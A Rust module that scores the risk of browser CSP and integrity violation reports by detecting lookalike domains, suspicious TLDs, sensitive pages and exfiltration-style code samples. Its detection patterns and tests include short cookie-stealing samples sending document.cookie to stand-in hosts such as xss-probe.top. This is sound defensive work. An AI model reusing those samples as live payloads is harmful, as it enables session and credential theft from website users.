//! Risk of an issue (ADR 0029): signals read from a report, and the level they add up to.
//! Pure and offline. A signal is stored as `name` or `name:value`, once per name.

use crate::enrich::host_matches;
use crate::ingest::Violation;
use crate::policy;
use std::collections::BTreeSet;

pub const LEVELS: &[&str] = &["high", "medium", "low"];
pub const NEW_HOST: &str = "new-host";
pub const OWN_HOST: &str = "own-host";
pub const ALLOWED_HOST: &str = "allowed-host";

/// One of these is enough for `high`.
const STRONG: &[&str] = &["lookalike", "exfil-sample"];
/// Signs of a misconfiguration: without a strong signal the level is `low`.
const MITIGATING: &[&str] = &[OWN_HOST, ALLOWED_HOST];
/// Vendors of one policy compared for lookalikes: policies come from reports and can be forged.
const MAX_VENDORS: usize = 100;

const SUSPICIOUS_TLDS: &[&str] = &[
    "xyz", "top", "icu", "click", "cfd", "sbs", "cyou", "buzz", "quest",
];

/// Words in domains that say nothing about whose domain it is.
const GENERIC: &[&str] = &[
    "analytics",
    "api",
    "apis",
    "app",
    "assets",
    "cdn",
    "checkout",
    "cloud",
    "data",
    "images",
    "img",
    "js",
    "login",
    "media",
    "online",
    "pay",
    "payment",
    "secure",
    "shop",
    "static",
    "stats",
    "store",
    "support",
    "tag",
    "tags",
    "tracking",
    "web",
    "www",
];

/// Browsers cut samples to 40 characters, so the call alone must be enough.
const EXFIL: &[&str] = &["fetch('//", "fetch(\"//", "fetch(`//", "newimage().src"];
const SUSPICIOUS_CODE: &[&str] = &[
    "document.cookie",
    "localstorage",
    "eval(",
    "atob(",
    "fromcharcode",
];

/// Only these report types name a blocked script or host.
pub fn applies(v: &Violation) -> bool {
    matches!(v.report_type, "csp" | "integrity") && !v.is_noise
}

fn name(signal: &str) -> &str {
    signal.split_once(':').map_or(signal, |(n, _)| n)
}

/// Adds a signal unless one with its name is there. Signs of a misconfiguration count only in the
/// first scored batch: reports can be forged, and a later one must not hide an attack.
pub fn add(reasons: &mut Vec<String>, signal: String, scored_before: bool) {
    let n = name(&signal);
    if (scored_before && MITIGATING.contains(&n)) || reasons.iter().any(|r| name(r) == n) {
        return;
    }
    reasons.push(signal);
}

/// Reasons of merged issues, given per scored issue, the target first. A sign of a
/// misconfiguration stays only when all of them have it: it says nothing about the others.
pub fn merge(issues: &[&[String]]) -> Vec<String> {
    let mut out = vec![];
    for reason in issues.iter().flat_map(|r| r.iter()) {
        let n = name(reason);
        let all = || issues.iter().all(|r| r.iter().any(|x| name(x) == n));
        if !MITIGATING.contains(&n) || all() {
            add(&mut out, reason.clone(), false);
        }
    }
    out
}

pub fn level(reasons: &[String]) -> &'static str {
    let count = |set: &[&str]| reasons.iter().filter(|r| set.contains(&name(r))).count();
    if count(STRONG) > 0 {
        return "high";
    }
    if count(MITIGATING) > 0 {
        return "low";
    }
    match reasons.len() {
        0 | 1 => "low",
        2 => "medium",
        _ => "high",
    }
}

/// The higher of a stored level (None: not scored) and another one.
pub fn higher<'a>(stored: Option<&'a str>, other: &'a str) -> &'a str {
    let rank = |l: &str| LEVELS.iter().position(|x| *x == l);
    match stored {
        Some(s) if rank(s) < rank(other) => s,
        _ => other,
    }
}

/// Signals that differ between reports of one issue: the page and the code sample.
pub fn report_signals(v: &Violation, sensitive_paths: &[String]) -> Vec<String> {
    let mut out = vec![];
    let word = v
        .document_path
        .split(|c: char| !c.is_ascii_alphanumeric())
        .find_map(|w| sensitive_paths.iter().find(|s| s.eq_ignore_ascii_case(w)));
    if let Some(w) = word {
        out.push(format!("sensitive-page:{w}"));
    }
    if let Some(sample) = &v.sample {
        let code: String = sample
            .chars()
            .filter(|c| !c.is_whitespace())
            .collect::<String>()
            .to_ascii_lowercase();
        if EXFIL.iter().any(|p| code.contains(p)) {
            out.push("exfil-sample".into());
        }
        if SUSPICIOUS_CODE.iter().any(|p| code.contains(p)) {
            out.push("suspicious-code".into());
        }
    }
    out
}

/// Signals of the blocked host, compared with the project's allowed hosts and with the page and
/// policy of this one report, so a forged report cannot change how other issues are judged.
pub fn host_signals(v: &Violation, allowed_hosts: &[String]) -> Vec<String> {
    let host = bare(&v.blocked_host);
    if host.is_empty() {
        return vec![];
    }
    let domain = registrable(host);
    let own_hosts = || {
        allowed_hosts
            .iter()
            .map(|h| bare(h.strip_prefix("*.").unwrap_or(h)))
            .chain([bare(&v.document_host)])
    };
    let own: BTreeSet<&str> = own_hosts().filter_map(registrable).collect();
    if own_hosts().any(|h| h == host) || domain.is_some_and(|d| own.contains(d)) {
        return vec![OWN_HOST.into()];
    }
    let policies = v.policy.as_ref().map(|p| policy::parse(&p.1));
    let allowed: BTreeSet<String> = policies
        .iter()
        .flatten()
        .flatten()
        .filter(|(directive, _)| !directive.starts_with("report-"))
        .flat_map(|(_, sources)| sources.iter().filter_map(|s| source_host(s)))
        .collect();
    let mut out = vec![];
    if allowed
        .iter()
        .any(|p| host_matches(std::slice::from_ref(p), host))
    {
        out.push(ALLOWED_HOST.into());
    }
    let Some(domain) = domain else {
        return out;
    };
    let vendors: BTreeSet<&str> = allowed
        .iter()
        .filter_map(|h| registrable(h.strip_prefix("*.").unwrap_or(h)))
        .collect();
    if !vendors.contains(domain)
        && let Some(d) = own.iter().find(|d| imitates(domain, d, true)).or_else(|| {
            vendors
                .iter()
                .take(MAX_VENDORS)
                .find(|d| imitates(domain, d, false))
        })
    {
        out.push(format!("lookalike:{d}"));
    }
    if let Some(tld) = suspicious_tld(domain) {
        out.push(format!("suspicious-tld:{tld}"));
    }
    out
}

/// Host without its port. IPv6 hosts are in brackets and never match a domain.
fn bare(host: &str) -> &str {
    match host.rsplit_once(':') {
        Some((h, port)) if port.bytes().all(|b| b.is_ascii_digit()) => h,
        _ => host,
    }
}

fn registrable(host: &str) -> Option<&str> {
    if host.starts_with('[') || host.parse::<std::net::Ipv4Addr>().is_ok() {
        return None;
    }
    psl::domain_str(host)
}

/// The host of a policy source. Keywords, schemes, `*` and paths have none.
fn source_host(source: &str) -> Option<String> {
    let rest = source.split_once("://").map_or(source, |(_, r)| r);
    let host = rest.split('/').next().unwrap_or_default();
    let host = host.split(':').next().unwrap_or_default();
    (host.contains('.') && !host.starts_with('\'')).then(|| host.to_owned())
}

fn suspicious_tld(domain: &str) -> Option<&str> {
    let tld = domain.rsplit('.').next()?;
    SUSPICIOUS_TLDS.contains(&tld).then_some(tld)
}

/// Whether registrable domain `domain` imitates `of`. The same name under another TLD is usually
/// the same owner (example.ch, example.com), so it counts only under a suspicious TLD. Names built
/// around a brand count for the site's own domains only: google-analytics.com is not a fake google.com.
fn imitates(domain: &str, of: &str, own: bool) -> bool {
    let label = |d: &str| d.split('.').next().unwrap_or_default().to_owned();
    let (raw, brand) = (label(domain), label(of));
    // Longer labels are not valid in DNS.
    if raw.len() > 63 || brand.len() > 63 {
        return false;
    }
    if brand.len() < 4 || GENERIC.contains(&brand.as_str()) {
        return false;
    }
    if raw == brand {
        return domain != of && suspicious_tld(domain).is_some();
    }
    let (a, b) = (skeleton(&raw), skeleton(&brand));
    let max_edits = match b.chars().count() {
        0..5 => 0,
        5..9 => 1,
        _ => 2,
    };
    if edits(&a, &b) <= max_edits {
        return true;
    }
    own && (format!("-{a}-").contains(&format!("-{b}-"))
        || a.strip_prefix(&b)
            .or_else(|| a.strip_suffix(&b))
            .is_some_and(|rest| GENERIC.contains(&rest)))
}

/// Punycode decoded and characters that look alike folded to one.
/// shortcut: the common Latin, Cyrillic and Greek lookalikes only, take the Unicode confusables
/// table if others show up in reports.
fn skeleton(label: &str) -> String {
    let (unicode, _) = idna::domain_to_unicode(label);
    let folded: String = unicode
        .chars()
        .map(|c| match c {
            '0' | 'о' | 'ο' | 'ò' | 'ó' | 'ô' | 'õ' | 'ö' | 'ø' | 'ō' => 'o',
            '1' | 'ӏ' | 'ł' => 'l',
            '3' | 'е' | 'ё' | 'è' | 'é' | 'ê' | 'ë' | 'ē' | 'ę' => 'e',
            '5' | 'ѕ' | 'ś' | 'š' | 'ş' => 's',
            'а' | 'α' | 'à' | 'á' | 'â' | 'ã' | 'ä' | 'å' | 'ā' | 'ą' => 'a',
            'і' | 'ι' | 'ì' | 'í' | 'î' | 'ï' | 'ı' | 'ī' => 'i',
            'с' | 'ç' | 'ć' | 'č' => 'c',
            'у' | 'ý' | 'ÿ' => 'y',
            'ù' | 'ú' | 'û' | 'ü' | 'ū' | 'υ' => 'u',
            'р' | 'ρ' => 'p',
            'х' | 'χ' => 'x',
            'к' | 'κ' => 'k',
            'ј' => 'j',
            'ԁ' => 'd',
            'һ' => 'h',
            'ɡ' => 'g',
            'ν' => 'v',
            'ñ' | 'ń' => 'n',
            'ž' | 'ź' | 'ż' => 'z',
            c => c,
        })
        .collect();
    folded.replace("rn", "m").replace("vv", "w")
}

/// Edit distance where swapping two neighbours is one edit.
fn edits(a: &str, b: &str) -> usize {
    let (a, b): (Vec<char>, Vec<char>) = (a.chars().collect(), b.chars().collect());
    let mut d = vec![vec![0; b.len() + 1]; a.len() + 1];
    for i in 0..=a.len() {
        for j in 0..=b.len() {
            d[i][j] = if i == 0 || j == 0 {
                i + j
            } else {
                let same = usize::from(a[i - 1] != b[j - 1]);
                let mut n = (d[i - 1][j] + 1)
                    .min(d[i][j - 1] + 1)
                    .min(d[i - 1][j - 1] + same);
                if i > 1 && j > 1 && a[i - 1] == b[j - 2] && a[i - 2] == b[j - 1] {
                    n = n.min(d[i - 2][j - 2] + 1);
                }
                n
            };
        }
    }
    d[a.len()][b.len()]
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::ingest::{Sender, normalize, parse};

    const PATHS: &[&str] = &["checkout", "login"];

    fn report(blocked: &str, page: &str, policy: &str, sample: &str) -> Violation {
        let body = serde_json::json!({ "csp-report": {
            "document-uri": page, "blocked-uri": blocked, "effective-directive": "script-src-elem",
            "violated-directive": "script-src-elem", "original-policy": policy, "script-sample": sample,
        }});
        let raw = parse::parse(body.to_string().as_bytes()).unwrap().remove(0);
        let sender = Sender::from_request(&Default::default(), None);
        normalize(raw, 1, chrono::Utc::now(), vec![], &sender, true, &[])
    }

    fn signals(v: &Violation) -> Vec<String> {
        let paths: Vec<String> = PATHS.iter().map(|s| s.to_string()).collect();
        let mut out = host_signals(v, &[]);
        out.extend(report_signals(v, &paths));
        out
    }

    fn host(blocked: &str, policy: &str) -> Vec<String> {
        signals(&report(
            &format!("https://{blocked}/x.js"),
            "https://shop.example.com/",
            policy,
            "",
        ))
    }

    fn owned(s: &[&str]) -> Vec<String> {
        s.iter().map(|s| s.to_string()).collect()
    }

    #[test]
    fn own_hosts_are_a_misconfiguration() {
        for h in ["shop.example.com", "cdn.example.com:8443", "example.com"] {
            assert_eq!(host(h, ""), ["own-host"], "{h}");
        }
        let v = report(
            "https://cdn.acme.co.uk/a.js",
            "https://shop.example.com/",
            "",
            "",
        );
        assert_eq!(host_signals(&v, &owned(&["*.acme.co.uk"])), ["own-host"]);
        assert!(host_signals(&v, &owned(&["other.co.uk"])).is_empty());
        // Tenants of a shared host are not one site.
        let v = report(
            "https://evil.github.io/a.js",
            "https://shop.github.io/",
            "",
            "",
        );
        assert!(host_signals(&v, &[]).is_empty());
    }

    #[test]
    fn hosts_allowed_elsewhere_in_the_policy() {
        let policy = "script-src 'self'; img-src https://cdn.vendor.net/img/ *.pics.net; report-uri https://log.net/r";
        assert_eq!(host("cdn.vendor.net", policy), ["allowed-host"]);
        assert_eq!(host("a.pics.net", policy), ["allowed-host"]);
        assert!(host("log.net", policy).is_empty());
        assert!(host("x.vendor.net", policy).is_empty());
        assert!(host("cdn.vendor.net", "img-src https: *").is_empty());
    }

    #[test]
    fn lookalikes_of_the_own_domain() {
        for h in [
            "examp1e.com",
            "exmaple.com",
            "exarnple.com",
            "cdn.example-cdn.com",
            "secure-example.net",
            "examplecdn.com",
            "example.top",
            "xn--exmple-cua.com", // exämple.com
            "xn--xample-9uf.com", // Cyrillic е
        ] {
            assert!(
                host(h, "").contains(&"lookalike:example.com".to_owned()),
                "{h}: {:?}",
                host(h, "")
            );
        }
    }

    #[test]
    fn no_false_lookalikes() {
        let policy = "script-src https://www.google.com https://static.net https://js.stripe.com";
        for h in [
            "evil.example.net", // same name, usually the same owner
            "www.google-analytics.com",
            "fonts.googleapis.com",
            "www.googletagmanager.com",
            "fonts.gstatic.com",
            "cdn.jsdelivr.net",
            "unpkg.com",
            "10.0.0.1",
            "localhost",
            "[::1]:8080",
        ] {
            assert!(host(h, policy).is_empty(), "{h}: {:?}", host(h, policy));
        }
        // Only the generic word `cdn` in common with cdn.example.com.
        let v = report(
            "https://cdn-analytics-stats.xyz/a",
            "https://cdn.example.com/",
            "",
            "",
        );
        assert_eq!(signals(&v), ["suspicious-tld:xyz"]);
    }

    #[test]
    fn lookalikes_of_allowed_vendors() {
        let policy = "script-src https://js.stripe.com";
        assert_eq!(host("js.str1pe.com", policy), ["lookalike:stripe.com"]);
        assert!(host("stripe-reviews.com", policy).is_empty());
    }

    #[test]
    fn sensitive_pages_match_whole_words() {
        let page = |p: &str| {
            signals(&report(
                "eval",
                &format!("https://a.example.com{p}"),
                "",
                "",
            ))
        };
        assert_eq!(page("/de/Checkout-step2"), ["sensitive-page:checkout"]);
        assert!(page("/checkouts/loginname").is_empty());
        let v = report("eval", "https://a.example.com/checkout", "", "");
        assert!(report_signals(&v, &[]).is_empty(), "empty list: off");
    }

    #[test]
    fn code_samples() {
        let sample = |s: &str| signals(&report("inline", "https://a.example.com/", "", s));
        // Cut to 40 characters by the browser.
        assert_eq!(
            sample("fetch('//xss-probe.top/c?d='+document.co"),
            ["exfil-sample"]
        );
        assert_eq!(
            sample("new Image().src='//x.top/'+document.cookie"),
            ["exfil-sample", "suspicious-code"]
        );
        for s in [
            "localStorage.a",
            "eval(x)",
            "atob('eA')",
            "String.fromCharCode(1)",
        ] {
            assert_eq!(sample(s), ["suspicious-code"], "{s}");
        }
        assert!(sample("window.dataLayer=window.dataLayer||[];").is_empty());
        assert!(sample("fetch('/api/cart')").is_empty());
    }

    #[test]
    fn levels() {
        let l = |s: &[&str]| level(&owned(s));
        assert_eq!(l(&[]), "low");
        assert_eq!(l(&["new-host"]), "low");
        assert_eq!(l(&["new-host", "sensitive-page:checkout"]), "medium");
        assert_eq!(
            l(&["new-host", "sensitive-page:checkout", "suspicious-tld:xyz"]),
            "high"
        );
        assert_eq!(l(&["exfil-sample"]), "high");
        assert_eq!(
            l(&[
                "allowed-host",
                "new-host",
                "sensitive-page:a",
                "suspicious-tld:xyz"
            ]),
            "low"
        );
        assert_eq!(l(&["allowed-host", "lookalike:example.com"]), "high");
        assert_eq!(higher(None, "low"), "low");
        assert_eq!(higher(Some("high"), "low"), "high");
        assert_eq!(higher(Some("low"), "medium"), "medium");
    }

    #[test]
    fn signals_are_kept_once_and_later_reports_cannot_hide_an_attack() {
        let mut r = owned(&["sensitive-page:checkout"]);
        add(&mut r, "sensitive-page:login".into(), true);
        add(&mut r, "allowed-host".into(), true);
        assert_eq!(r, ["sensitive-page:checkout"]);
        add(&mut r, "allowed-host".into(), false);
        assert_eq!(r.len(), 2);
    }

    #[test]
    fn merged_issues_keep_a_mitigation_only_when_all_have_it() {
        let (a, b) = (owned(&["new-host"]), owned(&["allowed-host", "new-host"]));
        assert_eq!(merge(&[&a, &b]), ["new-host"]);
        assert_eq!(merge(&[&b, &a]), ["new-host"]);
        assert_eq!(merge(&[&b, &b]), ["allowed-host", "new-host"]);
    }

    #[test]
    fn oversized_labels_are_not_compared() {
        let long = format!("{}.com", "a".repeat(200));
        assert!(!imitates(&long, "example.com", true));
        assert!(!imitates("example.com", &long, true));
    }

    #[test]
    fn only_csp_and_integrity_without_noise() {
        let mut v = report("https://x.net/a", "https://a.example.com/", "", "");
        assert!(applies(&v));
        v.is_noise = true;
        assert!(!applies(&v));
        v.is_noise = false;
        v.report_type = "coep";
        assert!(!applies(&v));
    }
}
